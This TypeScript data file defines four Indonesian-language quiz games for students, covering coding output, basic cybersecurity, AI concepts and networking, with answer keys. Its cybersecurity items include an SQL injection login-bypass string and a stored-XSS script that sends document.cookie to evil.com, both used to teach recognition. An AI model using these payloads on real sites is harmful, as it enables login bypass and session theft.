export type ArcadeCategoryId = 'coding' | 'cyber' | 'ai' | 'network';

export interface ArcadeQuestion {
  id: string;
  tag: string;
  prompt: string;
  code?: string;
  language?: string;
  options: [string, string, string, string];
  correctIndex: 0 | 1 | 2 | 3;
  explanation: string;
}

export interface ArcadeGameMeta {
  id: ArcadeCategoryId;
  title: string;
  shortTitle: string;
  subtitle: string;
  badge: string;
  accentBg: string;
  questions: ArcadeQuestion[];
}

export const ARCADE_GAMES: Record<ArcadeCategoryId, ArcadeGameMeta> = {
  coding: {
    id: 'coding',
    title: 'Codingan Dasar — Code Bug & Output Match',
    shortTitle: 'Codingan Dasar',
    subtitle: 'Tebak output kode JS/Python/C++, temukan baris bug, dan susun logika algoritma.',
    badge: 'JS • PY • C++',
    accentBg: 'bg-[#ECFDF5]',
    questions: [
      {
        id: 'cod-1',
        tag: 'Output JS',
        prompt: 'Apa output dari potongan kode JavaScript berikut?',
        language: 'javascript',
        code: `const arr = [2, 4, 6];\nconst hasil = arr.map(x => x * 2).filter(x => x > 6);\nconsole.log(hasil);`,
        options: ['[4, 8, 12]', '[8, 12]', '[6, 12]', '[12]'],
        correctIndex: 1,
        explanation:
          'map mengalikan setiap elemen menjadi [4, 8, 12], lalu filter mengambil nilai > 6 sehingga hasilnya [8, 12].',
      },
      {
        id: 'cod-2',
        tag: 'Cari Bug',
        prompt: 'Fungsi Python ini seharusnya menjumlahkan angka 1 sampai n. Di baris mana bug-nya?',
        language: 'python',
        code: `1: def jumlahkan(n):\n2:     total = 0\n3:     for i in range(1, n):\n4:         total += i\n5:     return total`,
        options: [
          'Baris 2: total harus dimulai dari 1',
          'Baris 3: range(1, n) berhenti di n-1, harusnya range(1, n + 1)',
          'Baris 4: += tidak valid di Python',
          'Baris 5: return harus di dalam loop',
        ],
        correctIndex: 1,
        explanation:
          'Di Python, range(1, n) bersifat eksklusif di batas akhir. Agar angka n ikut dijumlahkan, gunakan range(1, n + 1).',
      },
      {
        id: 'cod-3',
        tag: 'Output C++',
        prompt: 'Berapakah nilai akhir x yang tercetak pada program C++ berikut?',
        language: 'cpp',
        code: `int x = 5;\nfor (int i = 0; i < 3; i++) {\n  if (i % 2 == 0) x += 2;\n  else x -= 1;\n}\ncout << x;`,
        options: ['7', '8', '9', '6'],
        correctIndex: 1,
        explanation:
          'i=0 (genap): x=5+2=7; i=1 (ganjil): x=7-1=6; i=2 (genap): x=6+2=8. Hasil akhir adalah 8.',
      },
      {
        id: 'cod-4',
        tag: 'Logika Algoritma',
        prompt:
          'Untuk menukar nilai variabel a dan b tanpa variabel tambahan (integer), urutan operasi XOR mana yang benar?',
        language: 'pseudocode',
        code: `a = 5; b = 9;\n// Langkah 1, 2, 3 ?`,
        options: [
          'a = a ^ b; b = a ^ b; a = a ^ b;',
          'a = a & b; b = a | b; a = a ^ b;',
          'a = a + b; b = a + b; a = a - b;',
          'b = a ^ b; b = a ^ b; a = b;',
        ],
        correctIndex: 0,
        explanation:
          'Properti XOR (x ^ x = 0 dan x ^ 0 = x) memungkinkan swap 3 langkah: a=a^b, b=a^b, a=a^b.',
      },
      {
        id: 'cod-5',
        tag: 'Output JS',
        prompt: 'Apa hasil console.log pada kode closure JavaScript berikut?',
        language: 'javascript',
        code: `function buatCounter() {\n  let c = 0;\n  return () => ++c;\n}\nconst hitung = buatCounter();\nconsole.log(hitung(), hitung());`,
        options: ['0 1', '1 1', '1 2', '2 2'],
        correctIndex: 2,
        explanation:
          'Closure mempertahankan variabel c di memori. Pemanggilan pertama ++c mengembalikan 1, pemanggilan kedua mengembalikan 2.',
      },
      {
        id: 'cod-6',
        tag: 'Output Python',
        prompt: 'Apa output dari slicing list Python berikut?',
        language: 'python',
        code: `kata = "TEKNOLOGI"\nprint(kata[::-1][:4])`,
        options: ['TEKN', 'IGOL', 'LOGI', 'IGON'],
        correctIndex: 1,
        explanation:
          'kata[::-1] membalik string menjadi "IGOLONKET", lalu [:4] mengambil 4 huruf pertama yaitu "IGOL".',
      },
      {
        id: 'cod-7',
        tag: 'Cari Bug',
        prompt: 'Mengapa binary search berikut bisa mengalami infinite loop pada array kecil?',
        language: 'javascript',
        code: `while (left < right) {\n  const mid = Math.floor((left + right) / 2);\n  if (arr[mid] < target) left = mid;\n  else right = mid;\n}`,
        options: [
          'Math.floor seharusnya Math.ceil',
          'Jika left + 1 === right dan arr[mid] < target, mid === left sehingga left tidak bergerak',
          'Kondisi while seharusnya left !== right',
          'else seharusnya right = mid + 1',
        ],
        correctIndex: 1,
        explanation:
          'Saat left=0, right=1, mid=0. Jika masuk cabang left = mid, nilai left tetap 0 selamanya. Harusnya left = mid + 1.',
      },
      {
        id: 'cod-8',
        tag: 'Kompleksitas',
        prompt:
          'Algoritma mencari elemen dalam array terurut berukuran 1.024 item dengan Binary Search membutuhkan maksimal berapa langkah perbandingan?',
        options: ['1024 langkah', '512 langkah', '10–11 langkah', '32 langkah'],
        correctIndex: 2,
        explanation:
          'Binary Search memiliki kompleksitas O(log2 n). Karena 2^10 = 1024, maksimal hanya butuh ~10-11 langkah.',
      },
    ],
  },

  cyber: {
    id: 'cyber',
    title: 'Cybersecurity Dasar — Phishing & Defense',
    shortTitle: 'Cybersecurity',
    subtitle: 'Deteksi link phishing, kenali celah SQLi/XSS, dan pecahkan sandi klasik.',
    badge: 'PHISHING • SQLi • CTF',
    accentBg: 'bg-[#FDA4AF]/35',
    questions: [
      {
        id: 'cyb-1',
        tag: 'Deteksi Phishing',
        prompt:
          'Kamu menerima SMS berisi link login portal akademik UIN Ar-Raniry. Mana URL yang merupakan jebakan phishing (typosquatting)?',
        options: [
          'https://siakad.ar-raniry.ac.id/login',
          'https://ar-raniry.ac.id/akademik',
          'https://siakad-ar-raniry.ac-id.verify-login.xyz',
          'https://fst.ar-raniry.ac.id',
        ],
        correctIndex: 2,
        explanation:
          'Domain asli selalu berakhir di .ar-raniry.ac.id. Link ketiga sebenarnya milik domain verify-login.xyz!',
      },
      {
        id: 'cyb-2',
        tag: 'Celah Web',
        prompt:
          "Penyerang mengetikkan `' OR '1'='1` di kolom username login agar bisa masuk tanpa password. Serangan ini disebut apa?",
        options: [
          'Cross-Site Scripting (XSS)',
          'SQL Injection (SQLi)',
          'Distributed Denial of Service (DDoS)',
          'Man-in-the-Middle (MitM)',
        ],
        correctIndex: 1,
        explanation:
          "Input `' OR '1'='1` memanipulasi query SQL database agar selalu bernilai TRUE. Pencegahannya adalah menggunakan Prepared Statements / Parameterized Query.",
      },
      {
        id: 'cyb-3',
        tag: 'Dekripsi Base64',
        prompt: 'Pesan rahasia ter-encode Base64 berikut berbunyi: "VElSMjY=". Apa teks aslinya? (Petunjuk: V=T, I=I, R=R...)',
        language: 'text',
        code: `Encoded (Base64): VElSMjY=\n(T=84 -> 01010100, I=73, R=82, 2=50, 6=54)`,
        options: ['TI26', 'TIR26', 'UIN26', 'KAS26'],
        correctIndex: 1,
        explanation:
          'Base64 "VElSMjY=" jika didekode per 6-bit menghasilkan karakter ASCII: T-I-R-2-6 ("TIR26").',
      },
      {
        id: 'cyb-4',
        tag: 'Caesar Cipher',
        prompt: 'Dengan geseran Caesar +3 (A→D, B→E), kata sandi terenkripsi "NDV" berarti apa?',
        options: ['KAS', 'GAS', 'PAS', 'MAS'],
        correctIndex: 0,
        explanation:
          'Geser mundur 3 huruf: N(-3)=K, D(-3)=A, V(-3)=S. Kata aslinya adalah "KAS"!',
      },
      {
        id: 'cyb-5',
        tag: 'Celah Web',
        prompt:
          'Sebuah kolom komentar menyimpan tag `<script>fetch("https://evil.com?c="+document.cookie)</script>` tanpa sanitasi sehingga dijalankan browser pengunjung lain. Ini adalah serangan:',
        options: [
          'Stored XSS (Cross-Site Scripting)',
          'CSRF (Cross-Site Request Forgery)',
          'Brute Force Attack',
          'ARP Spoofing',
        ],
        correctIndex: 0,
        explanation:
          'Stored XSS terjadi ketika script berbahaya tersimpan di server/database dan otomatis tereksekusi di browser korban yang membuka halaman.',
      },
      {
        id: 'cyb-6',
        tag: 'Social Engineering',
        prompt:
          'Seseorang menelepon mengaku dari "CS Bank" meminta kode OTP 6 digit yang baru masuk ke WhatsApp-mu dengan alasan pembatalan transaksi. Sikap pertahanan yang benar adalah:',
        options: [
          'Berikan OTP jika penelepon tahu nama lengkap kita',
          'Tolak dan tutup telepon, karena OTP bersifat rahasia mutlak dan CS resmi tidak pernah meminta OTP',
          'Kirim screenshot SMS OTP saja tanpa membacanya',
          'Minta mereka mengirim surat resmi dulu baru kirim OTP',
        ],
        correctIndex: 1,
        explanation:
          'Social Engineering memanfaatkan kepanikan korban. Kode OTP adalah kunci otorisasi tunggal yang tidak boleh diberikan kepada siapa pun.',
      },
      {
        id: 'cyb-7',
        tag: 'Keamanan Password',
        prompt:
          'Mengapa developer wajib menyimpan password user di database menggunakan bcrypt / Argon2 (hash + salt), bukan MD5 biasa?',
        options: [
          'MD5 terlalu panjang ukurannya',
          'Hash dengan salt + slow key-derivation (bcrypt/Argon2) kebal terhadap Rainbow Table dan memperlambat brute-force',
          'MD5 tidak bisa dipakai di Node.js',
          'bcrypt bisa di-decrypt balik menjadi password asli oleh admin',
        ],
        correctIndex: 1,
        explanation:
          'MD5 sangat cepat dihitung GPU dan rentan Rainbow Table. Salt unik + algoritma lambat seperti bcrypt/Argon2 melindungi dari crack massal.',
      },
      {
        id: 'cyb-8',
        tag: 'HTTPS & TLS',
        prompt: 'Apa fungsi utama gembok HTTPS (TLS) saat mahasiswa membuka web Kas TI 26 di WiFi kampus?',
        options: [
          'Menyembunyikan alamat IP laptop dari router sepenuhnya',
          'Mengenkripsi lalu lintas data antara browser & server agar tidak bisa disadap/diubah di jaringan publik',
          'Membuat kuota internet menjadi gratis',
          'Menghapus virus di laptop pengguna secara otomatis',
        ],
        correctIndex: 1,
        explanation:
          'TLS/HTTPS menjamin kerahasiaan (encryption) dan integritas data selama transit di jaringan WiFi publik agar terhindar dari sniffing/MitM.',
      },
    ],
  },

  ai: {
    id: 'ai',
    title: 'AI Dasar — AI Concept Sorter',
    shortTitle: 'AI Dasar',
    subtitle: 'Bedakan Supervised vs Unsupervised, Training vs Inference, Token, dan Overfitting.',
    badge: 'ML • LLM • ETIKA',
    accentBg: 'bg-[#FDE68A]/70',
    questions: [
      {
        id: 'ai-1',
        tag: 'Kategori ML',
        prompt:
          'Melatih model AI untuk memprediksi harga kos di Banda Aceh menggunakan dataset masa lalu yang sudah diberi label harga sebenarnya termasuk jenis:',
        options: [
          'Supervised Learning',
          'Unsupervised Learning',
          'Reinforcement Learning',
          'Zero-Shot Prompting',
        ],
        correctIndex: 0,
        explanation:
          'Supervised Learning menggunakan data berlabel (input fitur + target label harga) untuk melatih model melakukan prediksi/regresi.',
      },
      {
        id: 'ai-2',
        tag: 'Kategori ML',
        prompt:
          'Mengelompokkan ribuan data transaksi mahasiswa tanpa label kategori sebelumnya menggunakan algoritma K-Means Clustering termasuk:',
        options: [
          'Supervised Learning',
          'Unsupervised Learning',
          'Transfer Learning',
          'Classification',
        ],
        correctIndex: 1,
        explanation:
          'Unsupervised Learning menemukan pola atau klaster tersembunyi dari data yang tidak memiliki label target.',
      },
      {
        id: 'ai-3',
        tag: 'Siklus Model',
        prompt:
          'Ketika model TensorFlow.js yang sudah dilatih di browser dipakai untuk menebak gambar tulisan tangan baru dari user, proses ini disebut:',
        options: ['Backpropagation', 'Data Augmentation', 'Inference', 'Tokenization'],
        correctIndex: 2,
        explanation:
          'Training adalah fase belajar menyesuaikan bobot, sedangkan Inference adalah fase menggunakan model terlatih untuk membuat prediksi pada data baru.',
      },
      {
        id: 'ai-4',
        tag: 'Diagnostik Model',
        prompt:
          'Model AI mendapat akurasi 99.8% di data latih (training), tapi anjlok menjadi 52% saat diuji pada data baru (validation/test). Kondisi ini disebut:',
        options: ['Underfitting', 'Overfitting', 'Gradient Exploding', 'Quantization'],
        correctIndex: 1,
        explanation:
          'Overfitting terjadi ketika model "menghafal" detail/noise data latih sehingga gagal melakukan generalisasi pada data baru.',
      },
      {
        id: 'ai-5',
        tag: 'Konsep LLM',
        prompt: 'Dalam Large Language Model (LLM) seperti Gemini, apa yang dimaksud dengan "Token"?',
        options: [
          'Kunci API rahasia untuk login',
          'Unit potongan teks (kata/sub-kata/simbol) yang diproses model sebagai angka',
          'Chip GPU khusus milik Google',
          'Jumlah file PDF yang diunggah user',
        ],
        correctIndex: 1,
        explanation:
          'Tokenizer memecah kalimat menjadi potongan token (rata-rata ~3-4 karakter bahasa Inggris atau 1 kata pendek) sebelum diubah menjadi vektor embedding.',
      },
      {
        id: 'ai-6',
        tag: 'Neural Network',
        prompt: 'Mengapa fungsi aktivasi non-linear (seperti ReLU) sangat penting di hidden layer Neural Network?',
        options: [
          'Agar model bisa mempelajari pola kompleks yang tidak bisa dipisahkan garis lurus',
          'Agar ukuran file CSS menjadi lebih kecil',
          'Supaya GPU berjalan tanpa listrik',
          'Untuk menghapus semua angka positif',
        ],
        correctIndex: 0,
        explanation:
          'Tanpa fungsi aktivasi non-linear seperti ReLU (max(0, x)), tumpukan layer Neural Network hanya setara dengan satu fungsi linear sederhana.',
      },
      {
        id: 'ai-7',
        tag: 'Etika & Keamanan AI',
        prompt:
          'Model AI generatif kadang menjawab dengan sangat percaya diri padahal faktanya keliru atau mengarang referensi. Fenomena ini disebut:',
        options: ['Data Leakage', 'AI Hallucination', 'Model Pruning', 'Fine-tuning'],
        correctIndex: 1,
        explanation:
          'AI Hallucination terjadi saat model memprediksi token yang terdengar meyakinkan secara statistik, tetapi tidak akurat secara faktual.',
      },
      {
        id: 'ai-8',
        tag: 'Etika & Privasi',
        prompt:
          'Mengapa tidak disarankan menempelkan (paste) data sensitif seperti token admin atau KTP mahasiswa ke layanan AI publik tanpa anonimisasi?',
        options: [
          'Karena AI tidak bisa membaca huruf kapital',
          'Risiko kebocoran privasi data apabila prompt dicatat/dipakai ulang dalam sistem pihak ketiga',
          'Karena akan merusak layar monitor',
          'AI hanya menerima format gambar PNG',
        ],
        correctIndex: 1,
        explanation:
          'Selalu terapkan prinsip data minimization & masking identitas (seperti sensor nama/NIM di portal kas ini) sebelum mengirim data ke layanan eksternal.',
      },
    ],
  },

  network: {
    id: 'network',
    title: 'IT & Jaringan Dasar — Binary & OSI Match',
    shortTitle: 'IT & Jaringan',
    subtitle: 'Konversi biner-desimal kilat, port jaringan populer, layer OSI, & perintah Linux.',
    badge: 'BINARY • PORT • LINUX',
    accentBg: 'bg-[#F4F4F5]',
    questions: [
      {
        id: 'net-1',
        tag: 'Konversi Biner',
        prompt: 'Berapakah nilai desimal dari bilangan biner 8-bit `00101010`?',
        options: ['38', '42', '44', '52'],
        correctIndex: 1,
        explanation:
          'Bit aktif berada di posisi 2^5 (32) + 2^3 (8) + 2^1 (2) = 32 + 8 + 2 = 42.',
      },
      {
        id: 'net-2',
        tag: 'Konversi Desimal',
        prompt: 'Angka desimal `26` (angkatan kita!) dalam representasi biner 6-bit adalah:',
        options: ['011010', '011100', '010110', '101010'],
        correctIndex: 0,
        explanation: '26 = 16 + 8 + 2 = 2^4 + 2^3 + 2^1 -> 011010.',
      },
      {
        id: 'net-3',
        tag: 'Port Jaringan',
        prompt: 'Port standar default untuk koneksi aman SSH (Secure Shell) ke server Linux adalah:',
        options: ['Port 21', 'Port 22', 'Port 53', 'Port 443'],
        correctIndex: 1,
        explanation:
          'SSH menggunakan port 22, FTP port 21, DNS port 53, HTTP port 80, dan HTTPS port 443.',
      },
      {
        id: 'net-4',
        tag: 'Protokol & Port',
        prompt:
          'Protokol apa yang menerjemahkan nama domain seperti `uin-arraniry.ac.id` menjadi alamat IP, dan bekerja di port berapa?',
        options: ['DHCP • Port 67', 'DNS • Port 53', 'SMTP • Port 25', 'HTTP • Port 80'],
        correctIndex: 1,
        explanation:
          'DNS (Domain Name System) menerjemahkan nama domain ke IP address dan umumnya berjalan di port 53 (UDP/TCP).',
      },
      {
        id: 'net-5',
        tag: 'Model OSI',
        prompt:
          'Pada model 7-layer OSI, di layer manakah router bekerja membaca alamat IP untuk menentukan rute paket?',
        options: [
          'Layer 2 (Data Link)',
          'Layer 3 (Network)',
          'Layer 4 (Transport)',
          'Layer 7 (Application)',
        ],
        correctIndex: 1,
        explanation:
          'Switch bekerja di Layer 2 (MAC Address), sedangkan Router bekerja di Layer 3 Network menggunakan IP Address.',
      },
      {
        id: 'net-6',
        tag: 'Terminal Linux',
        prompt: 'Perintah Linux mana yang digunakan untuk mencari teks "error" di dalam file `server.log`?',
        options: [
          'chmod "error" server.log',
          'grep "error" server.log',
          'mkdir "error" server.log',
          'pwd server.log',
        ],
        correctIndex: 1,
        explanation:
          '`grep` digunakan untuk mencari pola teks di dalam file atau output stream.',
      },
      {
        id: 'net-7',
        tag: 'Terminal Linux',
        prompt: 'Apa arti perintah `chmod +x deploy.sh` di terminal Linux?',
        options: [
          'Menghapus file deploy.sh secara permanen',
          'Memberikan izin eksekusi (executable) ke file deploy.sh',
          'Mengganti nama file menjadi x',
          'Mengompresi file menjadi format .zip',
        ],
        correctIndex: 1,
        explanation:
          '`chmod +x` menambahkan permission execute (x) agar skrip shell dapat dijalankan langsung sebagai program.',
      },
      {
        id: 'net-8',
        tag: 'Subnetting Dasar',
        prompt:
          'Pada jaringan IPv4 dengan subnet mask `/24` (255.255.255.0), berapa jumlah maksimal alamat IP host yang dapat dipakai oleh perangkat?',
        options: ['256 host', '254 host', '128 host', '255 host'],
        correctIndex: 1,
        explanation:
          'Dari 256 alamat (2^8), 1 dipakai sebagai Network ID (.0) dan 1 sebagai Broadcast (.255), sehingga tersisa 254 IP host aktif.',
      },
    ],
  },
};
